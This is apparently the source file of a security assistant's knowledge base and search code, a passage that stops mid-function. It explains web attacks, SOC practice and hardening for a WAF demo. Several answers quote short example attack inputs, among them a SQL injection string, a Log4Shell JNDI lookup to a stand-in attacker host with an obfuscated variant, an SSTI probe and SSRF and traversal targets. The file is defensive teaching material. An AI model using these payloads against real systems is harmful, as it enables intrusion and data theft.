// Sentinel Security Assistant: a retrieval engine over a curated knowledge
// base, plus live answers about the current run. It runs in the browser,
// needs no external AI service, and never invents an answer: if nothing in
// the knowledge base matches well enough it says so and suggests questions.

export const KB = [
  // ---------------------------------------------------------- Sentinel itself
  { id: 'what-is-sentinel', cat: 'Sentinel', q: ['What is Sentinel?', 'What does this platform do?', 'what is this dashboard'], k: 'sentinel platform waf soc overview',
    a: 'Sentinel is a web application firewall (WAF) with an autonomous response brain and a SOC console. Every request to the protected shop is inspected by the engine (normaliser, SQLi/XSS/command-injection/traversal analysers and extended rules); the brain correlates the verdicts and blocks, challenges or escalates without a human; and the console shows every number from one event log.', see: ['#/live', 'Attack lab'] },
  { id: 'brain-decides', cat: 'Sentinel', q: ['How does the brain decide?', 'How is confidence calculated?', 'what is noisy-or', 'why did the brain block'], k: 'brain confidence noisy or evidence threshold decision autonomous',
    a: 'Each piece of evidence has a weight p (for example 0.35 for a request blocked by a signature, 0.30 for each extra attack family, 0.60 for sharing a fingerprint with a blocked attacker). Confidence = 1 − Π(1 − pᵢ) over the last 60 seconds. At 0.90 the brain blocks the source, at 0.70 it challenges or rate-limits, at 0.40 it watchlists. Every action shows its evidence, so the number can be recomputed by hand.', see: ['#/brain', 'Response brain'] },
  { id: 'guardrails', cat: 'Sentinel', q: ['What stops the brain from blocking real users?', 'What are the guardrails?', 'can the brain make mistakes'], k: 'guardrails allowlist approval rollback expire monitor false positive',
    a: 'The brain never acts on the allowlist; anything wider than one address (a /24 network block) waits for a human to approve; every action expires (1 hour by default); analysts can roll any action back; and the admin can switch the brain to monitor-only, where it still decides and alerts but enforces nothing. Each behavioural detector also has a test proving it does not fire on normal shoppers.', see: ['#/brain', 'Response brain'] },
  { id: 'protection-off', cat: 'Sentinel', q: ['What does protection OFF do?', 'what is monitor mode', 'why did the attack succeed'], k: 'protection off monitor mode breached succeed',
    a: 'With protection OFF the engine and the brain still inspect and decide, but nothing is blocked, so attacks reach the shop. The shop reports when a payload would have worked, which the console marks as BREACHED. It exists to show the difference Sentinel makes. Protection is restored automatically when the run ends.', see: ['#/live', 'Attack lab'] },
  { id: 'what-simulated', cat: 'Sentinel', q: ['What is real and what is simulated?', 'Is the demo fake?', 'are the attacks real'], k: 'real simulated fake demo ip address user agent',
    a: 'Real: every request is a real HTTP request; the engine and brain are Sentinel\'s Go code (compiled to WebAssembly) running at the edge; the shop is a separate private service; every number is counted from the event log. Simulated: source addresses (documentation ranges) and tool user agents, because a browser has one IP and cannot set User-Agent. Packet framing below HTTP in the capture is reconstructed around the real HTTP bytes.', see: ['#/about', 'How this demo works'] },
  { id: 'verdicts', cat: 'Sentinel', q: ['What do blocked, dropped and challenged mean?', 'verdict meaning'], k: 'blocked dropped challenged allowed verdict',
    a: 'Blocked: the engine matched a signature on that request (403). Dropped: the brain had already blocked the source, so the request was refused before inspection. Challenged: the brain required a browser challenge (source rate-limited, bot fingerprint, or protected account) and the client did not pass it. Allowed: the request reached the shop; if it also says BREACHED, the attack worked.' },
  { id: 'rule-ranges', cat: 'Sentinel', q: ['What do the rule numbers mean?', 'rule id ranges'], k: 'rule id number 1xxx 2xxx 3xxx 4xxx 7xxx 9xxx',
    a: '1xxx SQL injection (tokenizer), 2xxx cross-site scripting, 3xxx OS command injection, 4xxx path traversal, 7xxx parser disagreements (dual-parse check), 9xxx extended rules (Log4Shell, SSTI, XXE, SSRF, NoSQL, LDAP, XPath, CRLF, smuggling, uploads, scanners). Ask "what is rule 9021" for any single rule.', see: ['#/detections', 'Detections & Sigma'] },
  { id: 'export', cat: 'Sentinel', q: ['How do I export evidence?', 'download pcap', 'export logs to SIEM'], k: 'export evidence pcap pcapng jsonl siem zeek stix sigma report pdf',
    a: 'Event log as JSONL and the packet capture as pcapng (Evidence & export); Zeek-format http/conn/notice logs (Network logs); IOCs as CSV or STIX 2.1 (Threat intel); detections as Sigma (Detections); blocklists as Cisco ACL, ASA, iptables, nftables, nginx or Cloudflare (Analyst toolkit); and the run report as PDF.', see: ['#/evidence', 'Evidence & export'] },
  { id: 'gaps', cat: 'Sentinel', q: ['What can Sentinel not stop?', 'known gaps', 'weaknesses'], k: 'gap weakness limitation not covered open redirect',
    a: 'Known gaps, shown openly: open redirects have no signature yet; a very slow attacker under every behavioural threshold is only seen by signatures; header-shape fingerprints can be changed by a careful bot (TLS fingerprints need a paid Cloudflare plan); and console data has no off-platform backup.', see: ['#/architecture', 'Security architecture'] },

  // ------------------------------------------------------------ web attacks
  { id: 'sqli', cat: 'Web attacks', q: ['What is SQL injection?', 'How do I prevent SQL injection?', 'sqli'], k: 'sql injection sqli database query union',
    a: 'SQL injection happens when user input is concatenated into a SQL query, so input like \' OR \'1\'=\'1 changes the query\'s logic or appends UNION SELECT to read other tables. Prevent it with parameterised queries or prepared statements everywhere, least-privilege database accounts, and input validation (for example ids must be integers). A WAF is a second layer, not the fix.', see: ['#/live', 'Attack lab: SQL injection'] },
  { id: 'xss', cat: 'Web attacks', q: ['What is cross-site scripting?', 'What is XSS?', 'stored vs reflected xss'], k: 'xss cross site scripting script reflected stored dom csp',
    a: 'XSS lets an attacker run JavaScript in other users\' browsers. Reflected XSS echoes input from the request (a search box); stored XSS saves it (a review) and serves it to every visitor; DOM XSS happens in client-side code. Prevent it with context-aware output encoding, a templating engine that escapes by default, a strict Content-Security-Policy, and HttpOnly cookies so scripts cannot read sessions.' },
  { id: 'csrf', cat: 'Web attacks', q: ['What is CSRF?', 'cross-site request forgery'], k: 'csrf cross site request forgery token samesite',
    a: 'CSRF tricks a logged-in user\'s browser into sending a request they did not intend (for example changing their e-mail). Defend with SameSite cookies (Lax or Strict), anti-CSRF tokens on state-changing requests, and checking the Origin header. Sentinel\'s own session cookies are SameSite=Strict.' },
  { id: 'ssrf', cat: 'Web attacks', q: ['What is SSRF?', 'server-side request forgery', 'cloud metadata attack'], k: 'ssrf server side request forgery metadata 169.254.169.254 internal',
    a: 'SSRF makes the server fetch a URL the attacker chooses: cloud metadata (169.254.169.254, which can leak credentials), localhost admin pages or internal services. Defend with an allowlist of destinations, blocking private and link-local ranges after DNS resolution, IMDSv2 on AWS, and no redirects on server-side fetches. Sentinel rules 9007, 9008 and 9021 cover it.' },
  { id: 'cmdi', cat: 'Web attacks', q: ['What is command injection?', 'os command injection'], k: 'command injection cmdi shell rce',
    a: 'Command injection happens when input reaches a shell, so ; | && or $( ) run extra commands as the web server user. Never build shell commands from input: call programs with an argument array (no shell), validate input strictly, and run the service with minimal privileges.' },
  { id: 'traversal', cat: 'Web attacks', q: ['What is path traversal?', 'directory traversal', 'LFI'], k: 'path traversal directory lfi local file inclusion ../',
    a: 'Path traversal uses ../ sequences (often encoded) to read files outside the intended folder, such as /etc/passwd or configuration with secrets. Defend by mapping user choices to ids instead of file names, canonicalising the path and checking it stays inside the base directory, and running with least privilege.' },
  { id: 'log4shell', cat: 'Web attacks', q: ['What is Log4Shell?', 'CVE-2021-44228'], k: 'log4shell log4j jndi cve-2021-44228',
    a: 'Log4Shell (CVE-2021-44228) is a remote-code-execution bug in Apache Log4j 2: logging a string like ${jndi:ldap://attacker/a} made the server fetch and run attacker code. Fix by upgrading Log4j (2.17.1 or later), blocking outbound LDAP/RMI from servers, and inventorying dependencies (SBOM). Attackers obfuscate it as ${${lower:j}ndi:...}; Sentinel rule 9001 and Cloudflare\'s managed rules both cover it.' },
  { id: 'ssti', cat: 'Web attacks', q: ['What is template injection?', 'SSTI'], k: 'ssti template injection jinja twig',
    a: 'Server-side template injection happens when user input is rendered as a template, so {{7*7}} returns 49 and object-traversal payloads reach code execution. Never pass user input as the template itself; pass it as data, and use sandboxed template engines.' },
  { id: 'xxe', cat: 'Web attacks', q: ['What is XXE?', 'xml external entity'], k: 'xxe xml external entity doctype',
    a: 'XXE abuses XML parsers that resolve external entities, letting a document read local files or make requests. Disable DTDs and external entity resolution in the parser; prefer JSON where possible.' },
  { id: 'upload', cat: 'Web attacks', q: ['How do I secure file uploads?', 'web shell upload'], k: 'file upload web shell php extension',
    a: 'Store uploads outside the web root, generate your own file names, allowlist extensions and verify content type by inspecting the file, never execute uploaded files, set size limits, and scan them. A web shell is a script uploaded to a folder the server executes, giving the attacker remote control.' },
  { id: 'open-redirect', cat: 'Web attacks', q: ['What is an open redirect?'], k: 'open redirect phishing next url',
    a: 'An open redirect forwards users to any URL given in a parameter (?next=https://evil.example), so phishing links can start on your trusted domain. Only redirect to relative paths or an allowlist of your own hosts. Sentinel has no signature for this yet, so the attack lab shows it succeeding.' },
  { id: 'owasp-top10', cat: 'Web attacks', q: ['What is the OWASP Top 10?', 'owasp top ten list'], k: 'owasp top 10 ten risks a01 a03',
    a: 'OWASP Top 10 (2021): A01 Broken Access Control, A02 Cryptographic Failures, A03 Injection (includes XSS), A04 Insecure Design, A05 Security Misconfiguration, A06 Vulnerable and Outdated Components, A07 Identification and Authentication Failures, A08 Software and Data Integrity Failures, A09 Security Logging and Monitoring Failures, A10 Server-Side Request Forgery.' },
  { id: 'waf-vs-firewall', cat: 'Web attacks', q: ['What is a WAF?', 'difference between a WAF and a firewall', 'waf vs ips'], k: 'waf web application firewall network firewall ips difference layer 7',
    a: 'A network firewall filters by address, port and protocol (layers 3-4). An IPS inspects packets for known exploit signatures. A WAF understands HTTP (layer 7): it parses URLs, headers, cookies and bodies and blocks attacks against web applications such as SQL injection and XSS. They complement each other; a WAF is not a substitute for secure code.' },

  // ------------------------------------------------------- accounts and bots
  { id: 'brute-force', cat: 'Accounts & bots', q: ['What is a brute-force attack?', 'How do I stop password guessing?'], k: 'brute force password guessing hydra lockout',
    a: 'Brute force tries many passwords against one account. Defend with MFA, rate limits per account and per source, progressive delays or temporary protection (not permanent lockout, which attackers can abuse), breached-password checks, and alerts on many failures. Sentinel\'s brain protects the account after about 10 failures in 60 seconds and blocks a single attacking source.' },
  { id: 'credential-stuffing', cat: 'Accounts & bots', q: ['What is credential stuffing?', 'difference between brute force and credential stuffing'], k: 'credential stuffing leaked passwords reuse botnet',
    a: 'Credential stuffing replays e-mail and password pairs leaked from other sites, spread across many IP addresses so per-IP limits do not trigger. Brute force guesses many passwords for one account. Defend with MFA, breached-password detection, bot detection on the login (fingerprints, challenges) and monitoring the overall login failure rate. Sentinel challenges the shared bot fingerprint.' },
  { id: 'ddos', cat: 'Accounts & bots', q: ['What is a DDoS attack?', 'layer 7 flood', 'how to stop ddos'], k: 'ddos dos denial of service flood botnet layer 7',
    a: 'A denial-of-service attack exhausts a service\'s capacity; distributed (DDoS) attacks use many machines. Layer 3/4 floods are absorbed by network providers and CDNs; layer 7 floods send valid-looking HTTP requests to expensive pages. Defend with a CDN, rate limiting, caching, challenges for suspicious clients and autoscaling. Sentinel rate-limits fast sources and challenges a flooding fingerprint.' },
  { id: 'scraping', cat: 'Accounts & bots', q: ['What is web scraping and is it an attack?', 'price scraping bot'], k: 'scraping scraper bot price oat-011',
    a: 'Scraping (OWASP OAT-011) is automated collection of content, such as competitors copying prices or stock. It is not always malicious, but heavy scraping costs money and leaks business data. Detect it by request rate, sequential item access and a lack of normal browsing; respond with rate limits and challenges.' },
  { id: 'mfa', cat: 'Accounts & bots', q: ['What is MFA?', 'Is SMS two-factor safe?', '2fa'], k: 'mfa 2fa multi factor authentication otp passkey sms',
    a: 'Multi-factor authentication requires something you know plus something you have or are. It stops most credential-stuffing and phishing of passwords. Phishing-resistant options (passkeys and FIDO2 security keys) are strongest; authenticator-app codes are good; SMS is better than nothing but vulnerable to SIM swapping.' },
  { id: 'passwords', cat: 'Accounts & bots', q: ['How should passwords be stored?', 'password hashing best practice'], k: 'password storage hash bcrypt argon2 salt pbkdf2',
    a: 'Never store passwords in plain text or with fast hashes (MD5, SHA-1, SHA-256). Use a slow, salted password hash: Argon2id, scrypt, bcrypt, or PBKDF2 with a high iteration count. Sentinel stores its passwords with PBKDF2-SHA256 at 100,000 rounds. The Analyst toolkit can identify a hash type.', see: ['#/toolkit/hash', 'Hash tools'] },

  // ------------------------------------------------------------- phishing
  { id: 'phishing-spot', cat: 'Phishing & e-mail', q: ['How do I spot a phishing e-mail?', 'is this e-mail phishing'], k: 'phishing email spot signs suspicious',
    a: 'Check the real sender address (not just the display name), whether Reply-To points elsewhere, failed SPF/DKIM/DMARC, urgency or threats, links whose real destination differs from the text, look-alike domains (paypa1.com), unexpected attachments, and requests for credentials or payment. Paste the headers into the Analyst toolkit\'s e-mail analyser and any link into the URL analyser.', see: ['#/toolkit/email', 'E-mail header analyser'] },
  { id: 'spf-dkim-dmarc', cat: 'Phishing & e-mail', q: ['What are SPF, DKIM and DMARC?', 'email authentication'], k: 'spf dkim dmarc email authentication dns',
    a: 'SPF lists which servers may send mail for a domain. DKIM signs messages so changes are detectable. DMARC tells receivers what to do when SPF or DKIM fail and the visible From domain is not aligned (none, quarantine or reject) and where to send reports. Together they stop exact-domain spoofing; they do not stop look-alike domains.' },
  { id: 'bec', cat: 'Phishing & e-mail', q: ['What is business e-mail compromise?', 'BEC'], k: 'bec business email compromise invoice fraud wire',
    a: 'Business e-mail compromise impersonates an executive, supplier or colleague, often from a look-alike domain or a hacked mailbox, to get payments or data. Watch for Reply-To mismatches and changed bank details. Verify payment changes by phone using a known number, never the one in the e-mail.' },
  { id: 'phish-response', cat: 'Phishing & e-mail', q: ['What should I do if I clicked a phishing link?', 'clicked phishing'], k: 'clicked phishing link what to do response',
    a: 'Report it to security immediately; do not be embarrassed, speed matters. If you entered credentials, change the password and revoke sessions, and check MFA is on. Security should pull the e-mail from all mailboxes, block the domain and URL, check sign-in logs for the account, and isolate the device if anything was downloaded or run.' },
  { id: 'phish-sim', cat: 'Phishing & e-mail', q: ['What is a phishing simulation?', 'phishing awareness testing'], k: 'phishing simulation awareness training campaign gophish',
    a: 'A phishing simulation sends harmless, authorised test e-mails to staff to measure click and report rates and to target training. It needs written approval, clear scope, no real credential capture, and a supportive follow-up rather than punishment.' },

  // ------------------------------------------------------------ SOC process
  { id: 'soc', cat: 'SOC', q: ['What does a SOC do?', 'what is a security operations centre'], k: 'soc security operations center analyst tier',
    a: 'A security operations centre monitors, detects, investigates and responds to threats around the clock. Tier 1 analysts triage alerts, tier 2 investigate incidents, tier 3 hunt threats and tune detections, and the SOC manager owns process and escalation. Its tools usually include a SIEM, EDR, network monitoring, case management and threat intelligence.' },
  { id: 'ir-phases', cat: 'SOC', q: ['What are the phases of incident response?', 'NIST incident response', 'incident response steps'], k: 'incident response phases nist preparation detection containment eradication recovery lessons',
    a: 'NIST SP 800-61: 1) Preparation, 2) Detection and analysis, 3) Containment, eradication and recovery, 4) Post-incident activity (lessons learned). In Sentinel, detection is the engine and brain, containment is the brain\'s blocks and challenges, the case tracks analysis and recovery, and the incident report captures lessons learned.', see: ['#/cases', 'Cases'] },
  { id: 'triage', cat: 'SOC', q: ['How do I triage an alert?', 'alert triage steps'], k: 'triage alert investigate steps priority',
    a: 'Confirm what fired and why (the evidence), check whether any request was allowed or succeeded, scope it (which sources, accounts and assets), check for related alerts, decide true or false positive, then contain, document and escalate by severity. In Sentinel: open the incident, read the brain\'s evidence, filter the protocol analyser for the source, and work the case checklist.' },
  { id: 'tiers', cat: 'SOC', q: ['What do P1, P2, P3 and P4 mean?', 'alert severity'], k: 'p1 p2 p3 p4 severity priority tier',
    a: 'P1: a source blocked at high confidence, or an attack that succeeded; act now. P2: a challenge, rate limit, protected account or a network block awaiting approval; act within the hour. P3: watchlist and contained incidents; review the same day. P4: expiries and rollbacks for the audit log.' },
  { id: 'false-positive', cat: 'SOC', q: ['What is a false positive?', 'false negative'], k: 'false positive negative true detection accuracy',
    a: 'A false positive is an alert or block on benign activity; a false negative is a missed attack. Both matter: false positives block customers and cause alert fatigue, false negatives let attacks through. Sentinel measures false positives in every run with real-shopper traffic and shows misses as BREACHED.' },
  { id: 'ioc', cat: 'SOC', q: ['What is an IOC?', 'indicator of compromise', 'ioc vs ttp'], k: 'ioc indicator compromise ttp tactics techniques procedures',
    a: 'Indicators of compromise are artefacts that suggest an attack: IP addresses, domains, file hashes, user agents. They are easy for attackers to change. TTPs (tactics, techniques and procedures) describe behaviour, such as credential stuffing from rotating addresses, and are harder to change, so detections built on behaviour last longer.', see: ['#/intel', 'Threat intel & IOCs'] },
  { id: 'attack-framework', cat: 'SOC', q: ['What is MITRE ATT&CK?', 'what is the cyber kill chain'], k: 'mitre att&ck attack framework kill chain tactics techniques',
    a: 'MITRE ATT&CK is a knowledge base of adversary tactics (the goal, such as Initial Access) and techniques (how, such as T1190 Exploit Public-Facing Application). The Lockheed Martin kill chain is an older linear model: recon, weaponisation, delivery, exploitation, installation, command and control, actions on objectives.', see: ['#/matrix', 'ATT&CK coverage'] },
  { id: 'siem', cat: 'SOC', q: ['What is a SIEM?', 'what is SOAR'], k: 'siem soar log correlation automation playbook',
    a: 'A SIEM collects and correlates logs from many systems to detect threats and support investigations. SOAR automates response steps with playbooks. Sentinel\'s brain is a small, focused SOAR for web attacks, and its exports (JSONL, Zeek logs, Sigma rules, STIX) feed a SIEM.' },
  { id: 'sigma', cat: 'SOC', q: ['What is Sigma?', 'sigma rules'], k: 'sigma rules detection format yaml',
    a: 'Sigma is a vendor-neutral YAML format for detection rules over logs. A converter turns a Sigma rule into a query for a specific SIEM. Sentinel publishes its brain\'s detections as Sigma rules, including correlation rules for thresholds such as "10 failed logins for one account in 60 seconds".', see: ['#/detections', 'Detections & Sigma'] },
  { id: 'threat-hunting', cat: 'SOC', q: ['What is threat hunting?'], k: 'threat hunting hypothesis proactive',
    a: 'Threat hunting is proactively searching for attacks that did not trigger alerts, starting from a hypothesis ("is anyone scraping the catalogue below the threshold?") and testing it in the data. Use the Threat hunt view with queries such as "verdict:allowed path:/login | count by src".', see: ['#/hunt', 'Threat hunt'] },
  { id: 'pcap', cat: 'SOC', q: ['How do I read a packet capture?', 'wireshark basics', 'what is pcap'], k: 'pcap pcapng wireshark packet capture analysis filter',
    a: 'A packet capture records network packets for analysis. Start with the statistics (protocol hierarchy, conversations, endpoints) to see who talked to whom, filter to the suspect (ip.src == 203.0.113.21), follow the stream to read the full request and response, and check expert info for errors. Sentinel\'s analyser supports Wireshark-style display filters and exports pcapng.', see: ['#/analyser', 'Protocol analyser'] },

  // ------------------------------------------------------------ hardening
  { id: 'security-headers', cat: 'Hardening', q: ['Which HTTP security headers should I set?', 'CSP HSTS headers'], k: 'security headers csp hsts x-frame-options content security policy',
    a: 'Strict-Transport-Security (force HTTPS), Content-Security-Policy (limit where scripts load from; the strongest XSS mitigation), X-Content-Type-Options: nosniff, a frame-ancestors CSP directive or X-Frame-Options (clickjacking), Referrer-Policy, and Permissions-Policy. Set cookies HttpOnly, Secure and SameSite.' },
  { id: 'tls', cat: 'Hardening', q: ['What TLS settings are secure?', 'https best practice'], k: 'tls ssl https certificate version cipher',
    a: 'Use TLS 1.2 and 1.3 only, modern AEAD ciphers (AES-GCM, ChaCha20-Poly1305) with forward secrecy, HSTS, automatic certificate renewal, and redirect HTTP to HTTPS. Disable SSLv3, TLS 1.0 and 1.1.' },
  { id: 'patching', cat: 'Hardening', q: ['Why is patching important?', 'vulnerability management'], k: 'patching vulnerability management cve update',
    a: 'Most breaches use known vulnerabilities with patches available. Keep an inventory of software and dependencies, track CVEs that affect them, prioritise by exploitation (CISA KEV) and exposure, patch internet-facing systems first, and use a WAF to buy time (virtual patching) while fixes roll out.' },
  { id: 'least-privilege', cat: 'Hardening', q: ['What is least privilege?', 'zero trust'], k: 'least privilege zero trust access control',
    a: 'Least privilege gives every user, service and process only the access it needs. Zero trust assumes the network is hostile: authenticate and authorise every request, segment networks, and verify device health. In Sentinel the shop has no public route at all; only the WAF can reach it.' },
  { id: 'logging', cat: 'Hardening', q: ['What should be logged for security?'], k: 'logging what to log audit retention',
    a: 'Log authentication (successes and failures), authorisation failures, administrative and configuration changes, input-validation failures, and security decisions, with accurate time (NTP), the source address and user. Send logs off the system they describe, protect them from tampering, and set retention to cover your investigation window.' },

  // ------------------------------------------------------- Cisco and networks
  { id: 'cisco-type7', cat: 'Cisco & network', q: ['Is Cisco type 7 password encryption secure?', 'cisco password types'], k: 'cisco type 7 type 5 type 8 type 9 password secret',
    a: 'No. Type 7 is reversible obfuscation that anyone can decode in one step (try the decoder in the Analyst toolkit). Type 5 is salted MD5 and crackable. Use type 9 (scrypt) or type 8 (PBKDF2-SHA256): "enable algorithm-type scrypt secret ..." and "username x algorithm-type scrypt secret ...".', see: ['#/toolkit/cisco7', 'Type 7 decoder'] },
  { id: 'cisco-hardening', cat: 'Cisco & network', q: ['How do I harden a Cisco router?', 'cisco ios hardening checklist'], k: 'cisco ios hardening router switch ssh vty aaa snmp',
    a: 'Use enable secret (type 8/9), AAA, SSH version 2 only on VTY lines with an access-class, exec-timeout, login block-for, a login banner; disable the HTTP server, CDP on untrusted ports, small servers and source routing; use SNMPv3 (no public/private, no RW); send logs to a syslog server with timestamps and NTP; and on switches enable port security, BPDU Guard, DHCP snooping and dynamic ARP inspection. The Cisco config auditor checks all of these.', see: ['#/toolkit/cisco', 'Cisco config auditor'] },
  { id: 'acl', cat: 'Cisco & network', q: ['What is an ACL?', 'wildcard mask', 'standard vs extended acl'], k: 'acl access control list wildcard mask standard extended cisco',
    a: 'An access control list filters traffic by rules evaluated top-down with an implicit deny at the end. Standard ACLs match source only; extended ACLs match source, destination, protocol and ports. Cisco ACLs use wildcard masks, the inverse of the subnet mask: /24 is 0.0.0.255. The blocklist exporter turns the brain\'s blocks into a ready ACL.', see: ['#/toolkit/blocklist', 'Blocklist export'] },
  { id: 'vlan-attacks', cat: 'Cisco & network', q: ['How do I stop VLAN hopping and ARP spoofing?', 'layer 2 attacks'], k: 'vlan hopping arp spoofing dhcp starvation layer 2 switch',
    a: 'VLAN hopping: set access ports to "switchport mode access", disable DTP ("switchport nonegotiate"), and use an unused native VLAN on trunks. ARP spoofing: dynamic ARP inspection. Rogue DHCP: DHCP snooping with only uplinks trusted. MAC flooding: port security. Rogue switches: BPDU Guard.' },
  { id: 'subnetting', cat: 'Cisco & network', q: ['How do I calculate a subnet?', 'what is cidr'], k: 'subnet cidr calculate mask hosts network broadcast',
    a: 'CIDR /n means the first n bits are the network. Hosts = 2^(32−n) − 2 (for /24: 254). Network address = IP AND mask; broadcast = network OR the inverse mask. The subnet calculator in the Analyst toolkit does it and tells you whether an address is private, documentation-only or public.', see: ['#/toolkit/subnet', 'Subnet calculator'] },
  { id: 'syslog-severity', cat: 'Cisco & network', q: ['What are syslog severity levels?'], k: 'syslog severity levels emergency alert critical',
    a: '0 emergency, 1 alert, 2 critical, 3 error, 4 warning, 5 notice, 6 informational, 7 debug. Cisco messages look like %FACILITY-SEVERITY-MNEMONIC, for example %SEC_LOGIN-4-LOGIN_FAILED is a warning. The syslog analyser parses them and raises brute-force, config-change and port-scan alerts.', see: ['#/toolkit/syslog', 'Syslog analyser'] },
  { id: 'ids-ips', cat: 'Cisco & network', q: ['What is the difference between an IDS and an IPS?'], k: 'ids ips intrusion detection prevention inline',
    a: 'An IDS watches a copy of traffic and alerts; an IPS sits inline and can block. Inline blocking stops attacks but a false positive breaks legitimate traffic, which is why Sentinel combines inline signatures with confidence-gated, expiring behavioural actions.' },

  // --------------------------------------------------------- general / careers
  { id: 'ransomware', cat: 'General', q: ['How do I protect against ransomware?'], k: 'ransomware backup encryption extortion',
    a: 'Keep offline or immutable backups and test restores; patch internet-facing systems; enforce MFA, especially on remote access and e-mail; limit admin rights; segment networks; use EDR; and have an incident-response plan that covers both encryption and data-leak extortion.' },
  { id: 'cia', cat: 'General', q: ['What is the CIA triad?'], k: 'cia triad confidentiality integrity availability',
    a: 'Confidentiality (only authorised people see data), integrity (data is not altered without authorisation) and availability (systems work when needed). SQL injection mostly threatens confidentiality and integrity; DDoS threatens availability.' },
  { id: 'encryption-hashing', cat: 'General', q: ['What is the difference between encryption, hashing and encoding?'], k: 'encryption hashing encoding difference base64',
    a: 'Encoding (Base64, URL encoding) changes representation and is not security: anyone can reverse it. Encryption is reversible with a key and protects confidentiality. Hashing is one-way and verifies integrity or stores passwords (with slow, salted algorithms). Attackers use encoding to hide payloads, which is why Sentinel normalises input before inspecting it.', see: ['#/decoder', 'Decoder'] },
  { id: 'vuln-threat-risk', cat: 'General', q: ['What is the difference between a vulnerability, a threat and a risk?'], k: 'vulnerability threat risk difference',
    a: 'A vulnerability is a weakness (an unparameterised query). A threat is something that could exploit it (an attacker running sqlmap). Risk is the likelihood of that happening times its impact, which is what you prioritise.' },
];

const STOP = new Set('a an the is are was were be been do does did i me my we our you your it its this that these those of to in on at for with by from as and or but if then so what which who whom how why when where can could should would will shall may might must about into over under than too very just also please tell explain show give'.split(' '));
// Words that appear in many questions but say nothing about the topic.
const GENERIC = new Set(['best', 'good', 'way', 'practic', 'practice', 'difference', 'between', 'use', 'need', 'thing', 'mean', 'work', 'happen', 'get', 'make', 'type', 'list', 'some', 'any', 'one', 'new', 'right', 'safe', 'secure', 'stop', 'prevent', 'protect', 'basic', 'step']);
const SYN = { sqli: 'sql injection', xss: 'cross site scripting', csrf: 'cross site request forgery', ssrf: 'server side request forgery', rce: 'remote code execution', lfi: 'path traversal', ddos: 'denial service flood', dos: 'denial service', '2fa': 'mfa', otp: 'mfa', pwd: 'password', passwd: 'password', creds: 'credential', mail: 'email', 'e-mail': 'email', phish: 'phishing', bot: 'bots', ids: 'intrusion detection', ips: 'intrusion prevention', ir: 'incident response', fp: 'false positive', att: 'attack', waf: 'web application firewall' };
const stem = w => w.length > 4 ? w.replace(/(ing|ed|es|s|ly)$/, '') : w;
export function tokens(s) {
  const words = String(s).toLowerCase().replace(/[^a-z0-9.\-&@ ]+/g, ' ').split(/\s+/).filter(Boolean);
  const out = [];
  for (const w0 of words) { const w = w0.replace(/^[.-]+|[.-]+$/g, ''); if (!w || STOP.has(w)) continue; const syn = SYN[w]; if (syn) out.push(...syn.split(' ').map(stem)); out.push(stem(w)); }
  return out;
}

let INDEX;
function build() {
  const docs = KB.map(e => { const tf = new Map(); const add = (txt, wgt) => { for (const t of tokens(txt)) tf.set(t, (tf.get(t) || 0) + wgt); }; e.q.forEach(q => add(q, 3)); add(e.k, 2); add(e.a, 1); let len = 0; for (const v of tf.values()) len += v; return { e, tf, len }; });
  const df = new Map(); for (const d of docs) for (const t of d.tf.keys()) df.set(t, (df.get(t) || 0) + 1);
  const avg = docs.reduce((n, d) => n + d.len, 0) / docs.length;
  INDEX = { docs, df, avg, N: docs.length };
}
// BM25 ranking over the knowledge base.
export function search(question, n = 3) {
  if (!INDEX) build();
  const q = [...new Set(tokens(question))];
  if (!q.length) return [];
  const topical = q.filter(t => !GENERIC.has(t));
  const k1 = 1.4, b = 0.7;
  const scored = INDEX.docs.map(d => {
    let s = 0;
    for (const t of q) { const f = d.tf.get(t); if (!f) continue; const idf = Math.log(1 + (INDEX.N - INDEX.df.get(t) + 0.5) / (INDEX.df.get(t) + 0.5)); s += idf * (f * (k1 + 1)) / (f + k1 * (1 - b + b * d.len / INDEX.avg)); }
    const exact = d.e.q.some(x => x.toLowerCase().replace(/[?]/g, '') === String(question).toLowerCase().replace(/[?]/g, '').trim());
    const tq = topical.length ? topical : q;
    return { e: d.e, score: s + (exact ? 10 : 0), coverage: tq.filter(t => d.tf.has(t)).length / tq.length };
  }).filter(x => x.score > 0).sort((a, b) => b.score - a.score);
  return scored.slice(0, n);
}

// Live answers about the current run. data = { events, actions, brain, alerts, run, catalog, attackName }
export function liveAnswer(question, data) {
  const qs = String(question);
  const ql = qs.toLowerCase();
  const { events = [], actions = [], brain = {}, alerts = [], run, catalog = [], attackName = x => x } = data || {};
  const ipm = qs.match(/\b(\d{1,3}(?:\.\d{1,3}){3})(?:\/\d{1,2})?\b/);
  const rule = qs.match(/\brule\s*#?\s*(\d{4})\b|\b([1-9]\d{3})\b(?=.*rule)|\b(?:rule|id)\s+(\d{4})/i);
  const inc = qs.match(/\bINC-\d{4}\b/i);
  const fmtTs = t => new Date(t).toISOString().slice(11, 19);
  // "investigate <ip>" / "forensics on <ip>" -> point at the full forensic case
  if (ipm && /(investigat|forensic|dig into|full report on|analyse|analyze|look into|root cause)/.test(ql)) {
    return { title: `Investigate ${ipm[1]}`, text: `Opening the full forensic case for ${ipm[1]}: attributed tool, attack techniques, the safeguard chain per request, root cause for anything that got through, and response timing. Everything is reconstructed from the event log.`, live: true, see: ['#/forensics/' + ipm[1], 'Open forensics'] };
  }
  // route tool requests to the matching Analyst toolkit tool
  const TOOLROUTE = [
    [/(analyse|analyze|check|is this|scan).*(url|link|domain|website)|phish.*url|url.*phish/, '#/toolkit/url', 'Phishing URL analyser'],
    [/(e-?mail|header|spf|dkim|dmarc).*(analys|check|spoof|phish)|analys.*(e-?mail|header)/, '#/toolkit/email', 'E-mail header analyser'],
    [/(audit|harden|check).*(cisco|ios|router|switch|config)|cisco.*(audit|config)/, '#/toolkit/cisco', 'Cisco config auditor'],
    [/(decode|decrypt|crack).*(type ?7|cisco)|cisco.*type ?7/, '#/toolkit/cisco7', 'Cisco type 7 decoder'],
    [/(analys|parse|check).*(syslog|log)|syslog.*(analys|parse)/, '#/toolkit/syslog', 'Syslog analyser'],
    [/(export|generate|make|build).*(block ?list|acl|block rule|firewall rule)|block ?list/, '#/toolkit/blocklist', 'Blocklist export'],
    [/(calculat|work out|what.?s).*(subnet|cidr|netmask|wildcard)|subnet/, '#/toolkit/subnet', 'Subnet calculator'],
    [/(identif|what).*(hash)|hash.*(type|identif)|is this.*hash/, '#/toolkit/hash', 'Hash tools'],
    [/(decode|deobfuscat|unescape).*(payload|base64|url|hex|this)|\bdecoder\b/, '#/decoder', 'Decoder'],
